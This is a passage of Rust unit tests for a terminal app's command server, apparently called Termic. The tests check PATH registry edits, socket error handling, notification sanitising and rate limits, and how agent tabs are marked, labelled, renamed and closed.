            let out = std::process::Command::new("reg").args(args).output().unwrap();
            String::from_utf8_lossy(&out.stdout).into_owned()
        };
        reg(&["add", &full, "/v", "Path", "/t", "REG_EXPAND_SZ", "/d", r"%USERPROFILE%\tools;C:\Other\", "/f"]);
        let dir = Path::new(r"C:\Users\O'Brien\AppData\Local\termic\bin");
        let script = add_to_path_script("CurrentUser", &key, dir);
        run_powershell(&script).unwrap();
        run_powershell(&script).unwrap();
        // Already listed, under another case and with a trailing slash.
        run_powershell(&add_to_path_script("CurrentUser", &key, Path::new(r"c:\other"))).unwrap();
        let got = reg(&["query", &full, "/v", "Path"]);
        reg(&["delete", &full, "/f"]);
        assert!(got.contains("REG_EXPAND_SZ"), "{got}");
        assert!(
            got.contains(r"%USERPROFILE%\tools;C:\Other\;C:\Users\O'Brien\AppData\Local\termic\bin"),
            "{got}"
        );
        assert_eq!(got.matches("termic").count(), 2, "the key name and ONE entry: {got}");
    }

    #[test]
    fn socket_survives_garbage_lines() {
        let (sock, _guard) = spawn_server(StubHost::default());
        let mut stream = proto::local::connect(&sock).unwrap();
        stream.write_all(b"this is not json\n").unwrap();
        let mut reader = BufReader::new(stream.try_clone().unwrap());
        let reply: Reply = proto::read_msg(&mut reader).unwrap().unwrap();
        assert_eq!(reply.error.unwrap().code, ErrorCode::BadRequest);
        // The connection stays usable afterwards.
        proto::write_msg(&mut stream, &req(Command::Hello, None)).unwrap();
        let reply: Reply = proto::read_msg(&mut reader).unwrap().unwrap();
        assert!(reply.ok);
    }

    // ── tab selectors / part 2 (GH #138) ─────────────────────────────

    fn tab_state(
        id: &str,
        kind: &str,
        cli: &str,
        title: &str,
        state: Option<&str>,
        live: bool,
        is_default: bool,
    ) -> TabAgentState {
        TabAgentState { props: Default::default(), delegated: None, working_since: None,
            id: id.into(),
            kind: kind.into(),
            cli: cli.into(),
            title: title.into(),
            state: state.map(str::to_string),
            queued: 0,
            capable: state.is_some(),
            live,
            is_default,
        }
    }

    /// Push a per-tab snapshot for one task (aggregate derived).
    fn push_tabs(host: &StubHost, task: &str, aggregate: &str, tabs: Vec<TabAgentState>) {
        push_tabs_and_panes(host, task, aggregate, tabs, Vec::new());
    }

    fn push_tabs_and_panes(
        host: &StubHost,
        task: &str,
        aggregate: &str,
        tabs: Vec<TabAgentState>,
        pane_tabs: Vec<TabAgentState>,
    ) {
        let entry = TaskAgentState { usage: None, props: Default::default(),
            state: aggregate.into(),
            tabs: tabs.len() as u32 + pane_tabs.len() as u32,
            queued: tabs.iter().chain(pane_tabs.iter()).map(|t| t.queued).sum(),
            capable: tabs.iter().chain(pane_tabs.iter()).any(|t| t.capable),
            tab_states: tabs,
            pane_tab_states: pane_tabs,
            hydrated: true,
        };
        host.cache.update(HashMap::from([(task.to_string(), entry)]));
    }

    /// The canonical three-tab strip most selector tests run against:
    /// [1] claude (default), [2] codex titled "fixing tests", [3] shell.
    fn seed_strip(host: &StubHost) {
        push_tabs(
            host,
            "w3",
            "idle",
            vec![
                tab_state("tab-a", "agent", "claude", "claude", Some("idle"), true, true),
                tab_state("tab-b", "agent", "codex", "fixing tests", Some("idle"), true, false),
                tab_state("tab-c", "shell", "shell", "Terminal", None, true, false),
            ],
        );
    }

    fn w3(host: &StubHost) -> Task {
        host.tasks.iter().find(|t| t.id == "w3").unwrap().clone()
    }

    // ── show (v32) ───────────────────────────────────────────────────

    #[test]
    fn show_refuses_what_it_cannot_show_before_anything_is_kept() {
        let host = StubHost::default();
        let go = |files: &[&str], caption: &str, task: &str| {
            let files = files.iter().map(|f| f.to_string()).collect();
            handle(&req(Command::Show { files, caption: Some(caption.into()), task: Some(task.into()), project: None, cwd: None }, Some("tok")), &host)
        };
        let why = |r: Reply| r.error.unwrap().message;
        assert!(why(go(&[], "", "w3")).contains("1 to 10"));
        assert!(why(go(&["a"; 11], "", "w3")).contains("1 to 10"));
        assert!(why(go(&["a"], &"x".repeat(501), "w3")).contains("500"));
        assert_eq!(go(&["a"], "", "nope").error.unwrap().code, ErrorCode::NotFound);
        // Relative to the task, as an MCP client sends it.
        let missing = why(go(&["missing.png"], "", "w3")).replace('\\', "/");
        assert!(missing.contains("/tasks/web/solo/missing.png"), "{missing}");
        assert!(why(go(&["/"], "", "w3")).contains("not a file"));
    }

    #[test]
    fn show_is_limited_per_task() {
        let mut q = std::collections::VecDeque::new();
        let t = Instant::now();
        for _ in 0..30 { assert!(show_limit(&mut q, t).is_none()); }
        assert!(show_limit(&mut q, t).unwrap().contains("30 calls"));
        assert!(show_limit(&mut q, t + Duration::from_secs(601)).is_none());
    }

    // ── move (v30) ───────────────────────────────────────────────────

    fn move_req(task: &str, before: Option<&str>, edge: Option<&str>) -> Request {
        req(
            Command::Move {
                task: Some(task.into()), project: None,
                before: before.map(str::to_string), after: None, edge: edge.map(str::to_string), cwd: None,
            },
            Some("tok"),
        )
    }

    #[test]
    fn move_looks_its_target_up_in_the_same_project() {
        // "fix-auth" names a task in p1 AND in p2: scoped to solo's project
        // (p1) it is w1, not an ambiguity error.
        let host = StubHost::default();
        host.script_rpc("move_task", Ok(serde_json::json!({ "position": 1, "of": 2 })));
        let reply = handle(&move_req("w3", Some("fix-auth"), None), &host);
        assert!(reply.ok, "{:?}", reply.error);
        let p = rpc_params(&host, "move_task");
        assert_eq!((p["taskId"].as_str(), p["before"].as_str()), (Some("w3"), Some("w1")));
        let Some(ReplyData::Move(m)) = reply.data else { panic!("expected move") };
        assert_eq!((m.task.id.as_str(), m.position, m.of), ("w3", 1, 2));
        // solo lives in p1 only, so from w2 (p2) it is not found.
        let reply = handle(&move_req("w2", Some("solo"), None), &StubHost::default());
        assert_eq!(reply.error.unwrap().code, ErrorCode::NotFound);
    }

    #[test]
    fn move_takes_exactly_one_place_and_passes_a_refusal_through() {
        let host = StubHost::default();
        for r in [
            req(Command::Move { task: Some("w3".into()), project: None, before: None, after: None, edge: None, cwd: None }, Some("tok")),
            req(Command::Move { task: Some("w3".into()), project: None, before: Some("w1".into()), after: None, edge: Some("top".into()), cwd: None }, Some("tok")),
            move_req("w3", None, Some("middle")),
        ] {
            assert_eq!(handle(&r, &host).error.unwrap().code, ErrorCode::BadRequest);
        }
        let host = StubHost::default();
        host.script_rpc("move_task", Err("cli_move:refused: this task is in a group and moves among its members".into()));
        let e = handle(&move_req("w3", None, Some("top")), &host).error.unwrap();
        assert_eq!(e.code, ErrorCode::BadRequest);
        assert_eq!(e.message, "this task is in a group and moves among its members");
    }

    // ── notify ──────────────────────────────────────────────────────

    fn notify_req(message: Option<&str>, task: Option<&str>) -> Request {
        req(Command::Notify { message: message.map(String::from), asked: false, task: task.map(String::from), project: None, cwd: None }, Some("tok"))
    }

    fn notify_host(desktop: &str) -> StubHost {
        let host = StubHost::default();
        host.script_rpc("notify_user", Ok(serde_json::json!({ "title": "web · w3", "desktop": desktop, "appIdleMs": 5000 })));
        host
    }

    #[test]
    fn notify_shows_one_clean_line_and_says_what_the_user_already_hears() {
        let host = notify_host("shown");
        let r = handle(&notify_req(Some(" the build\n is\u{1b}]0;x\u{7} green "), Some("w3")), &host);
        assert!(r.ok, "{:?}", r.error);
        let p = rpc_params(&host, "notify_user");
        assert_eq!(p["taskId"], "w3");
        assert_eq!(p["message"], "the build is ]0;x green", "no control bytes, one line");
        let Some(ReplyData::Notify(d)) = r.data else { panic!() };
        assert!(d.notified && d.desktop == "shown");
        assert!(d.note.contains("already tells the user"), "{}", d.note);
    }

    #[test]
    fn notify_without_a_message_only_reports() {
        let host = notify_host("on");
        let r = handle(&notify_req(None, None), &host);
        let Some(ReplyData::Notify(d)) = r.data else { panic!() };
        assert!(!d.notified && d.phones.iter().all(|p| p.result.is_none()));
        assert!(rpc_params(&host, "notify_user")["message"].is_null());
    }

    /// The window of the task's profile was closed, and the message was lost
    /// after ten seconds: no banner, and no phone told either.
    #[test]
    fn notify_goes_on_to_the_phones_when_no_window_answers() {
        let host = StubHost::default();
        host.script_rpc("notify_user", Err("the Termic UI did not answer within 4000ms".into()));
        let Some(ReplyData::Notify(n)) = handle(&notify_req(Some("which branch?"), Some("w2")), &host).data else { panic!() };
        assert!(n.notified);
        assert_eq!(n.desktop, "closed");
    }

    #[test]
    fn notify_refuses_an_empty_or_long_message_and_an_unknown_task() {
        for m in ["", " \n ", &"x".repeat(NOTIFY_MAX_CHARS + 1)] {
            let e = handle(&notify_req(Some(m), Some("w3")), &notify_host("shown")).error.unwrap();
            assert_eq!(e.code, ErrorCode::BadRequest);
        }
        assert!(!handle(&notify_req(Some("hi"), Some("nope")), &notify_host("shown")).ok);
    }

    #[test]
    fn a_task_cannot_spam_the_user() {
        let mut sent = std::collections::VecDeque::new();
        let t = Instant::now();
        assert!(notify_limit(&mut sent, t).is_none());
        assert!(notify_limit(&mut sent, t + Duration::from_secs(3)).unwrap().contains("one message"));
        for i in 1..NOTIFY_PER_HOUR {
            assert!(notify_limit(&mut sent, t + Duration::from_secs(11 * i as u64)).is_none(), "{i}");
        }
        assert!(notify_limit(&mut sent, t + Duration::from_secs(600)).unwrap().contains("last hour"));
        assert!(notify_limit(&mut sent, t + Duration::from_secs(4200)).is_none(), "an hour on");
    }

    #[test]
    fn the_note_words_every_delay() {
        assert!(notify_note(30, -1).contains("30s unused"));
        assert!(notify_note(30, -1).contains("ended never"));
        assert!(notify_note(0, 120).contains("at once"));
    }

    // ── mark (GH #473) ───────────────────────────────────────────────

    fn mark_req(tab: Option<&str>, state: proto::MarkState) -> Request {
        req(
            Command::Mark { task: Some("w3".into()), project: None, tab: tab.map(str::to_string), state, cwd: None },
            Some("tok"),
        )
    }

    #[test]
    fn mark_hands_the_resolved_tab_and_state_to_the_webview() {
        for (sel, want) in [(Some("2"), "tab-b"), (Some("fixing tests"), "tab-b"), (None, "tab-a")] {
            let host = StubHost::default();
            seed_strip(&host);
            host.script_rpc("mark_tab", Ok(serde_json::json!({})));
            let reply = handle(&mark_req(sel, proto::MarkState::Attention), &host);
            assert!(reply.ok, "{sel:?}: {:?}", reply.error);
            let p = rpc_params(&host, "mark_tab");
            assert_eq!(p["taskId"], "w3");
            assert_eq!(p["tabId"], want, "{sel:?}: no tab means the default tab");
            assert_eq!(p["state"], "attention");
            let Some(ReplyData::Tab(d)) = reply.data else { panic!("expected tab") };
            assert_eq!(d.tab_id, want);
        }
    }

    #[test]
    fn mark_refuses_an_unknown_tab_and_says_what_the_webview_said() {
        let host = StubHost::default();
        seed_strip(&host);
        let reply = handle(&mark_req(Some("9"), proto::MarkState::Done), &host);
        assert!(!reply.ok);
        let host = StubHost::default();
        seed_strip(&host);
        host.script_rpc("mark_tab", Err("cli_mark:unknown_tab: that tab is not an open terminal tab".into()));
        let reply = handle(&mark_req(Some("tab-a"), proto::MarkState::Done), &host);
        let e = reply.error.unwrap();
        assert_eq!(e.code, ErrorCode::NotFound);
        assert_eq!(e.message, "that tab is not an open terminal tab");
    }

    // ── tab properties (GH #358) ─────────────────────────────────────

    fn prop_req(tab: Option<&str>, key: Option<&str>, value: Option<&str>) -> Request {
        req(
            Command::Prop {
                task: Some("w3".into()),
                project: None,
                tab: tab.map(str::to_string),
                key: key.map(str::to_string),
                value: value.map(str::to_string),
                cwd: None,
            },
            Some("tok"),
        )
    }

    fn props_host() -> StubHost {
        let host = StubHost::default();
        seed_strip(&host);
        host.script_rpc(
            "tab_props",
            Ok(serde_json::json!({
                "tabs": [
                    { "tab_id": "tab-a", "cli": "claude", "title": "claude",
                      "props": [{ "key": "status", "value": "ToDo" }, { "key": "ticket", "value": "ABC-1" }] },
                    { "tab_id": "tab-b", "cli": "codex", "title": "fixing tests",
                      "props": [{ "key": "ticket", "value": "ABC-2" }] },
                ],
                "collected": [
                    { "key": "status", "values": ["ToDo"] },
                    { "key": "ticket", "values": ["ABC-1", "ABC-2"] },
                ],
            })),
        );
        host
    }

    #[test]
    fn prop_set_lands_on_the_resolved_tab_through_the_webview() {
        // Every selector shape, shell tab included (renaming is not driving,
        // and neither is labelling): the `tab close` reach.
        for (sel, want) in [("2", "tab-b"), ("tab-b", "tab-b"), ("fixing tests", "tab-b"), ("3", "tab-c")] {
            let host = props_host();
            let reply = handle(&prop_req(Some(sel), Some("ticket"), Some(" ABC-2 ")), &host);
            assert!(reply.ok, "{sel:?}: {:?}", reply.error);
            let p = rpc_params(&host, "tab_props");
            assert_eq!(p["taskId"], "w3");
            assert_eq!(p["set"]["tabId"], want, "{sel:?}");
            assert_eq!(p["set"]["key"], "ticket");
            assert_eq!(p["set"]["value"], "ABC-2", "trimmed");
            let Some(ReplyData::Prop(d)) = reply.data else { panic!("expected prop") };
            assert_eq!(d.tab_id.as_deref(), Some(want));
            assert_eq!(d.collected[1].values, vec!["ABC-1", "ABC-2"]);
        }
    }

    #[test]
    fn prop_list_takes_no_tab_and_a_key_filters_it() {
        let host = props_host();
        let reply = handle(&prop_req(None, None, None), &host);
        assert!(reply.ok, "{:?}", reply.error);
        assert!(rpc_params(&host, "tab_props").get("set").is_none(), "a list writes nothing");
        let Some(ReplyData::Prop(d)) = reply.data else { panic!("expected prop") };
        assert_eq!(d.tab_id, None);
        assert_eq!(d.tabs.len(), 2);

        let host = props_host();
        let Some(ReplyData::Prop(d)) = handle(&prop_req(None, Some("status"), None), &host).data else {
            panic!("expected prop")
        };
        assert_eq!(d.collected.iter().map(|c| c.key.as_str()).collect::<Vec<_>>(), vec!["status"]);
        // Only tab-a holds `status`, so tab-b drops out of the filtered view.
        assert_eq!(d.tabs.iter().map(|t| t.tab_id.as_str()).collect::<Vec<_>>(), vec!["tab-a"]);
        assert!(d.tabs[0].props.iter().all(|p| p.key == "status"));
    }

    #[test]
    fn prop_refuses_what_it_cannot_write_before_any_rpc() {
        for (tab, key, value, why) in [
            // No tab: never a guess at the default one.
            (None, Some("ticket"), Some("x"), "which tab"),
            (Some("1"), Some("Bad Key"), Some("x"), "lowercase"),
            (Some("1"), Some("ticket"), Some("a\nb"), "one line"),
            (Some("1"), None, Some("x"), "needs a key"),
        ] {
            let host = props_host();
            let err = handle(&prop_req(tab, key, value), &host).error.expect("refused");
            assert_eq!(err.code, ErrorCode::BadRequest, "{why}");
            assert!(err.message.contains(why), "{why}: {}", err.message);
            assert!(host.rpc_calls.lock().unwrap().is_empty(), "{why}: reached the webview");
        }
    }

    #[test]
    fn prop_maps_the_webviews_typed_failures() {
        for (webview, code) in [
            ("cli_tab_prop:too_many: a tab holds at most 8", ErrorCode::BadRequest),
            ("cli_tab_prop:invalid: bad", ErrorCode::BadRequest),
            ("cli_tab_prop:unknown_tab: gone", ErrorCode::NotFound),
            ("cli_tab_prop:task_stopped: not open", ErrorCode::Unsupported),
            ("webview gone", ErrorCode::Internal),
        ] {
            let host = StubHost::default();
            seed_strip(&host);
            host.script_rpc("tab_props", Err(webview.into()));
            let err = handle(&prop_req(Some("1"), Some("k"), Some("v")), &host).error.expect("error");
            assert_eq!(err.code, code, "{webview}");
            assert!(!err.message.starts_with("cli_tab_prop"), "sentinel leaked: {}", err.message);
        }
    }

    // ── tab titles (GH #331) ─────────────────────────────────────────

    fn titled_tab_cmd(title: Option<&str>) -> Command {
        Command::Tab {
            agent_args: Vec::new(),
            task: Some("w3".into()),
            project: None,
            kind: proto::TabKind::Agent { id: "claude".into() },
            prompt: None,
            prompt_ref: None,
            wait: false,
            timeout_ms: None,
            resume: None,
            title: title.map(str::to_string),
            cwd: None,
        }
    }

    fn rename_req(tab: &str, title: &str) -> Request {
        req(
            Command::TabRename {
                task: Some("w3".into()),
                project: None,
                tab: tab.into(),
                title: title.into(),
                cwd: None,
            },
            Some("tok"),
        )
    }

    fn rpc_params(host: &StubHost, method: &str) -> serde_json::Value {
        let calls = host.rpc_calls.lock().unwrap();
        calls.iter().find(|(m, _)| m == method).map(|(_, p)| p.clone())
            .unwrap_or_else(|| panic!("{method} was not called"))
    }

    #[test]
    fn tab_title_rides_new_tab_trimmed_and_only_when_real() {
        for (given, sent) in [
            (Some("  reviewer "), serde_json::json!("reviewer")),
            (Some(""), serde_json::Value::Null),
            (None, serde_json::Value::Null),
        ] {
            let host = StubHost::default();
            seed_strip(&host);
            host.script_rpc(
                "new_tab",
                Ok(serde_json::json!({ "tabId": "tab-new", "cli": "claude", "title": "reviewer" })),
            );
            let reply = handle(&req(titled_tab_cmd(given), Some("tok")), &host);
            assert!(reply.ok, "{given:?}: {:?}", reply.error);
            assert_eq!(rpc_params(&host, "new_tab")["title"], sent, "{given:?}");
            let Some(ReplyData::Tab(t)) = reply.data else { panic!("expected tab") };
            // The reply carries what the webview says the tab is called.
            assert_eq!(t.title, "reviewer");
        }
    }

    #[test]
    fn tab_titles_a_selector_could_not_reach_are_refused_before_any_rpc() {
        for bad in ["   ", "2"] {
            let host = StubHost::default();
            seed_strip(&host);
            let err = handle(&req(titled_tab_cmd(Some(bad)), Some("tok")), &host)
                .error
                .expect("refused");
            assert_eq!(err.code, ErrorCode::BadRequest, "{bad:?}");
            assert!(host.rpc_calls.lock().unwrap().is_empty(), "{bad:?} reached the webview");

            let err = handle(&rename_req("1", bad), &host).error.expect("refused");
            assert_eq!(err.code, ErrorCode::BadRequest, "rename {bad:?}");
            assert!(host.rpc_calls.lock().unwrap().is_empty(), "rename {bad:?} reached the webview");
        }
    }

    #[test]
    fn tab_title_in_use_is_a_conflict_not_a_bad_agent() {
        // Same code as a duplicate task name, so a script can tell "pick
        // another title" from "that agent is not usable".
        let host = StubHost::default();
        seed_strip(&host);
        host.script_rpc(
            "new_tab",
            Err("cli_tab_title:conflict: tab [2] is already called \"fixing tests\"".into()),
        );
        let err = handle(&req(titled_tab_cmd(Some("Fixing Tests")), Some("tok")), &host)
            .error
            .expect("conflict");
        assert_eq!(err.code, ErrorCode::Conflict);
        assert!(err.message.contains("fixing tests"), "{}", err.message);
        // Any other webview failure keeps the pre-title mapping.
        let host = StubHost::default();
        seed_strip(&host);
        host.script_rpc("new_tab", Err("unknown agent: nope".into()));
        let err = handle(&req(titled_tab_cmd(Some("x")), Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::BadRequest);
    }

    #[test]
    fn tab_rename_resolves_every_selector_and_reaches_every_tab() {
        // The tab-close reach: renaming is not driving, so the shell tab
        // (write-only for send/attach) is renamable too.
        for (sel, want) in [("2", "tab-b"), ("tab-b", "tab-b"), ("fixing tests", "tab-b"), ("3", "tab-c")] {
            let host = StubHost::default();
            seed_strip(&host);
            host.script_rpc("rename_tab", Ok(serde_json::json!({ "title": "implementer" })));
            let reply = handle(&rename_req(sel, " implementer "), &host);
            assert!(reply.ok, "{sel:?}: {:?}", reply.error);
            let p = rpc_params(&host, "rename_tab");
            assert_eq!(p["taskId"], "w3");
            assert_eq!(p["tabId"], want, "{sel:?}");
            assert_eq!(p["title"], "implementer", "trimmed");
            let Some(ReplyData::Tab(t)) = reply.data else { panic!("expected tab") };
            assert_eq!(t.tab_id, want);
            assert_eq!(t.title, "implementer");
            assert!(t.prompt.is_none());
            // A rename opens nothing.
            assert!(host.rpc_calls.lock().unwrap().iter().all(|(m, _)| m == "rename_tab"));
        }
    }

    #[test]
    fn tab_rename_to_empty_is_the_reset_and_reports_the_automatic_title() {
        let host = StubHost::default();
        seed_strip(&host);
        // The webview answers with the title the tab went back to, which
        // the resolver's snapshot (still the custom one) cannot know.
        host.script_rpc("rename_tab", Ok(serde_json::json!({ "title": "Codex" })));
        let reply = handle(&rename_req("fixing tests", ""), &host);
        assert!(reply.ok, "{:?}", reply.error);
        assert_eq!(rpc_params(&host, "rename_tab")["title"], "");
        let Some(ReplyData::Tab(t)) = reply.data else { panic!("expected tab") };
        assert_eq!(t.title, "Codex");
    }

    #[test]
    fn tab_rename_maps_the_webviews_typed_failures() {
        for (webview, code) in [
            ("cli_tab_title:conflict: already called that", ErrorCode::Conflict),
            ("cli_tab_title:unknown_tab: that tab no longer exists", ErrorCode::NotFound),
            ("cli_tab_title:task_stopped: not open", ErrorCode::Unsupported),
            ("cli_tab_title:not_renamable: split pane", ErrorCode::Unsupported),
            ("webview gone", ErrorCode::Internal),
        ] {
            let host = StubHost::default();
            seed_strip(&host);
            host.script_rpc("rename_tab", Err(webview.into()));
            let err = handle(&rename_req("2", "x"), &host).error.expect("error");
            assert_eq!(err.code, code, "{webview}");
            assert!(!err.message.starts_with("cli_tab_title"), "sentinel leaked: {}", err.message);
        }
        // An unknown selector never reaches the webview.
        let host = StubHost::default();
        seed_strip(&host);
        assert!(handle(&rename_req("9", "x"), &host).error.is_some());
        assert!(host.rpc_calls.lock().unwrap().is_empty());
    }

    // ── tab close (GH #185) ──────────────────────────────────────────

    fn close_req(tab: &str, yes: bool) -> Request {
        req(
            Command::TabClose {
                task: Some("w3".into()),
                project: None,
                tab: tab.into(),
                yes,
                cwd: None,
            },
            Some("tok"),
        )
    }

    /// A strip whose close RPC succeeds, with a live PTY on the secondary
    /// agent tab so `killed_pty` has something to report.
    fn close_host() -> StubHost {
        let host = StubHost::default();
        seed_strip(&host);
        host.rpc_results
            .lock()
            .unwrap()
            .insert("close_tab".into(), Ok(serde_json::json!({})));
        host.tab_ptys
            .lock()
            .unwrap()
            .insert(("w3".into(), "tab-b".into()), "pty-b".into());
        host
    }

    #[test]
    fn tab_close_drops_the_tab_then_stops_the_pty() {
        let host = close_host();
        let reply = handle(&close_req("2", false), &host);
        assert!(reply.ok, "{:?}", reply.error);
        match reply.data {
            Some(ReplyData::TabClose(c)) => {
                assert_eq!(c.tab_id, "tab-b");
                assert_eq!(c.cli, "codex");
                // The label comes from the resolver's snapshot, so the
                // reply names the tab as the GUI showed it.
                assert_eq!(c.title, "fixing tests");
                assert!(!c.was_default);
                assert!(c.killed_pty);
            }
            other => panic!("expected tab_close, got {other:?}"),
        }
        // ORDER is the contract. Detach first, the archive rule: an
        // attached client learns why before its stream goes quiet.
        //
        // Then CLOSE, and only then stop. The reverse leaves TerminalPane
        // mounted over a dying agent, and its exit handler reads that as
        // the agent quitting by itself: it raises an "agent exited"
        // desktop notification at a caller who is by definition not
        // watching, and within RESUME_FAILURE_MS of a resume it clears
        // the tab's session id on disk, destroying the very pointer the
        // graceful stop exists to protect. The sweep still runs last so
        // termination is guaranteed by the time we answer.
        assert_eq!(
            *host.ops.lock().unwrap(),
            vec!["tab_detach:w3:tab-b:closed", "rpc:close_tab", "stop_tab:w3:tab-b"],
        );
        let calls = host.rpc_calls.lock().unwrap();
        let (_, params) = calls.iter().find(|(m, _)| m == "close_tab").expect("close_tab called");
        assert_eq!(params["taskId"], "w3");
        assert_eq!(params["tabId"], "tab-b");
    }

    #[test]
    fn tab_close_reaches_a_tab_by_every_selector_shape() {
        // Same resolution as send/wait/attach/logs; a caller must not
        // have to learn a second addressing scheme to clean up.
        for sel in ["tab-b", "2", "fixing tests", "CODEX"] {
            let host = close_host();
            let reply = handle(&close_req(sel, false), &host);
            assert!(reply.ok, "selector {sel:?}: {:?}", reply.error);
            match reply.data {
                Some(ReplyData::TabClose(c)) => assert_eq!(c.tab_id, "tab-b", "selector {sel:?}"),
                other => panic!("selector {sel:?}: {other:?}"),
            }
        }
    }

    #[test]
    fn tab_close_refuses_the_default_tab_without_yes() {
        let host = close_host();
        let reply = handle(&close_req("1", false), &host);
        assert!(!reply.ok);
        let e = reply.error.expect("refused");
        assert_eq!(e.code, ErrorCode::Unsupported);
        assert!(e.message.contains("default tab"), "{}", e.message);
        assert!(e.message.contains("--yes"), "{}", e.message);
        // A refusal must not have killed anything on the way to saying no.
        assert!(host.ops.lock().unwrap().is_empty(), "{:?}", host.ops.lock().unwrap());
    }

    #[test]
    fn tab_close_yes_takes_the_default_tab_and_says_it_comes_back() {
        let host = close_host();
        let reply = handle(&close_req("1", true), &host);
        assert!(reply.ok, "{:?}", reply.error);
        match reply.data {
            Some(ReplyData::TabClose(c)) => {
                assert_eq!(c.tab_id, "tab-a");
                assert!(c.was_default, "the caller has to know this one is durable");
                // No PTY was seeded for tab-a: an agent that was not
                // running must not be reported as stopped.
                assert!(!c.killed_pty);
            }
            other => panic!("expected tab_close, got {other:?}"),
        }
    }

    #[test]
    fn tab_close_guards_the_default_tab_whose_agent_already_exited() {
        // The guard is about what unqualified verbs RESOLVE to, not about
        // liveness: an exited default tab is still the resolution target,
        // and it is still durable.
        let host = StubHost::default();
        push_tabs(
            &host,
            "w3",
            "idle",
            vec![tab_state("tab-a", "agent", "claude", "claude", Some("idle"), false, true)],
        );
        host.rpc_results
            .lock()
            .unwrap()
            .insert("close_tab".into(), Ok(serde_json::json!({})));
        let reply = handle(&close_req("1", false), &host);
        assert!(!reply.ok, "a dead default tab is still guarded");
        assert_eq!(reply.error.unwrap().code, ErrorCode::Unsupported);
    }

    #[test]
    fn tab_close_reaches_a_shell_tab_that_no_other_verb_can() {
        // The one verb that is NOT bound by the write-only rule: closing
        // is not driving, and `termic tab --shell` can open one of these,
        // so refusing to close it would leave the litter #185 is about.
        let host = close_host();
        // No PtyRole on a shell tab, so the server finds no victim and
        // the WEBVIEW is the only side that knows a process died.
        host.rpc_results
            .lock()
            .unwrap()
            .insert("close_tab".into(), Ok(serde_json::json!({ "killedPty": true })));
        let reply = handle(&close_req("3", false), &host);
        assert!(reply.ok, "{:?}", reply.error);
        match reply.data {
            Some(ReplyData::TabClose(c)) => {
                assert_eq!(c.tab_id, "tab-c");
                assert_eq!(c.tab_kind, "shell");
                assert!(c.killed_pty, "the webview's kill has to count");
            }
            other => panic!("expected tab_close, got {other:?}"),
        }
        // Every OTHER tab-targeting verb still refuses it.
        let e = resolve_tab_selector(&host, &w3(&host), "3").unwrap_err();
        assert_eq!(e.code, ErrorCode::Unsupported);
        assert!(e.message.contains("write-only"), "{}", e.message);
    }

    #[test]
    fn tab_close_refuses_a_selector_that_matches_nothing() {
        let host = close_host();
        let reply = handle(&close_req("9", false), &host);
        assert_eq!(reply.error.expect("refused").code, ErrorCode::NotFound);
        // Nothing was signalled on the way to saying no.
        assert!(host.ops.lock().unwrap().is_empty());
    }

    #[test]
    fn tab_close_reports_a_webview_refusal_with_its_own_code() {
        // The store is the authority on the strip and can disagree with
        // the resolver's cache by a beat; its refusals keep real codes.
        for (sentinel, want) in [
            ("cli_tab_close:unknown_tab: that tab no longer exists", ErrorCode::NotFound),
            ("cli_tab_close:task_stopped: task x is not open in Termic", ErrorCode::Unsupported),
            ("cli_tab_close:not_closable: that tab lives in a split pane", ErrorCode::Unsupported),
            ("the webview went away", ErrorCode::Internal),
        ] {
            let host = close_host();
            host.rpc_results
                .lock()
                .unwrap()
                .insert("close_tab".into(), Err(sentinel.into()));
            let reply = handle(&close_req("2", false), &host);
            let e = reply.error.expect("refused");
            assert_eq!(e.code, want, "{sentinel}");
            // The webview's own message passes through: it is the side
            // that knows why, and the refusal lands BEFORE anything is
            // stopped, so there is no half-done state to explain away.
            assert!(!e.message.contains("stopped but"), "{}", e.message);
            // Refused means refused, with the agent still running.
            assert!(
                !host.ops.lock().unwrap().iter().any(|o| o.starts_with("stop_tab")),
                "a failed close must not have killed the agent: {:?}",
                host.ops.lock().unwrap(),
            );
        }
    }

    #[test]
    fn tab_close_warns_the_whole_task_when_it_takes_the_last_tab() {
        // Closing the last strip tab puts the TASK to sleep: the webview
        // unmounts its TaskView and the aux shell and any split-pane
        // agent die with it. Those carry their own attach sessions that
        // no per-tab notify covers, so they would get a bare disconnect.
        let host = StubHost::default();
        push_tabs(
            &host,
            "w3",
            "idle",
            vec![tab_state("tab-a", "agent", "claude", "claude", Some("idle"), true, true)],
        );
        host.rpc_results
            .lock()
            .unwrap()
            .insert("close_tab".into(), Ok(serde_json::json!({})));
        let reply = handle(&close_req("1", true), &host);
        assert!(reply.ok, "{:?}", reply.error);
        let ops = host.ops.lock().unwrap().clone();
        assert!(ops.contains(&"tab_detach:w3:tab-a:closed".to_string()), "{ops:?}");
        assert!(ops.contains(&"detach:w3:closed".to_string()), "{ops:?}");

        // With siblings left on the strip the task keeps running, so the
        // task-wide notify must NOT fire: telling every attached sibling
        // its session is ending is the blast radius this verb avoids.
        let host = close_host();
        let reply = handle(&close_req("2", false), &host);
        assert!(reply.ok, "{:?}", reply.error);
        assert!(
            !host.ops.lock().unwrap().iter().any(|o| o.starts_with("detach:")),
            "{:?}",
            host.ops.lock().unwrap(),
        );
    }

    #[test]
    fn tab_close_degraded_path_reports_the_real_kind() {
        // The two resolution paths must agree about tab_kind: it is a
        // documented four-value contract, and a script branching on
        // "shell" must not read "terminal" merely because resolution went
        // through the persisted fallback.
        let host = StubHost::default();
        host.rpc_results
            .lock()
            .unwrap()
            .insert("close_tab".into(), Ok(serde_json::json!({ "killedPty": true })));
        let persisted = |id: &str, cli: &str, run: Option<&str>| crate::PersistedTab { props: Default::default(), marked_unread: false, by_agent: false,
            agent_args: Vec::new(),
            id: id.into(),
            cli: cli.into(),
            title: None,
            custom_title: false,
            is_default: false,
            command: None,
            session_id: None,
            pane_leaf_id: None,
            run_member: run.map(str::to_string),
            pinned: false,
            scheduled: Vec::new(),
        };
        let mut host = host;
        host.tasks.iter_mut().find(|t| t.id == "w3").unwrap().persisted_tabs = vec![
            persisted("tab-sh", "shell", None),
            persisted("tab-run", "claude", Some("")),
            persisted("tab-ag", "claude", None),
        ];
        for (sel, want) in [("tab-sh", "shell"), ("tab-run", "run"), ("tab-ag", "agent")] {
            let reply = handle(&close_req(sel, false), &host);
            assert!(reply.ok, "{sel}: {:?}", reply.error);
            match reply.data {
                Some(ReplyData::TabClose(c)) => assert_eq!(c.tab_kind, want, "{sel}"),
                other => panic!("{sel}: {other:?}"),
            }
        }
    }

    /// `logs --tab` reads a run tab (`termic run` hands out its id); driving
    /// verbs still refuse it, and a shell stays unreachable for both.
    #[test]
    fn a_run_tab_is_readable_but_not_drivable() {
        let mut host = StubHost::default();
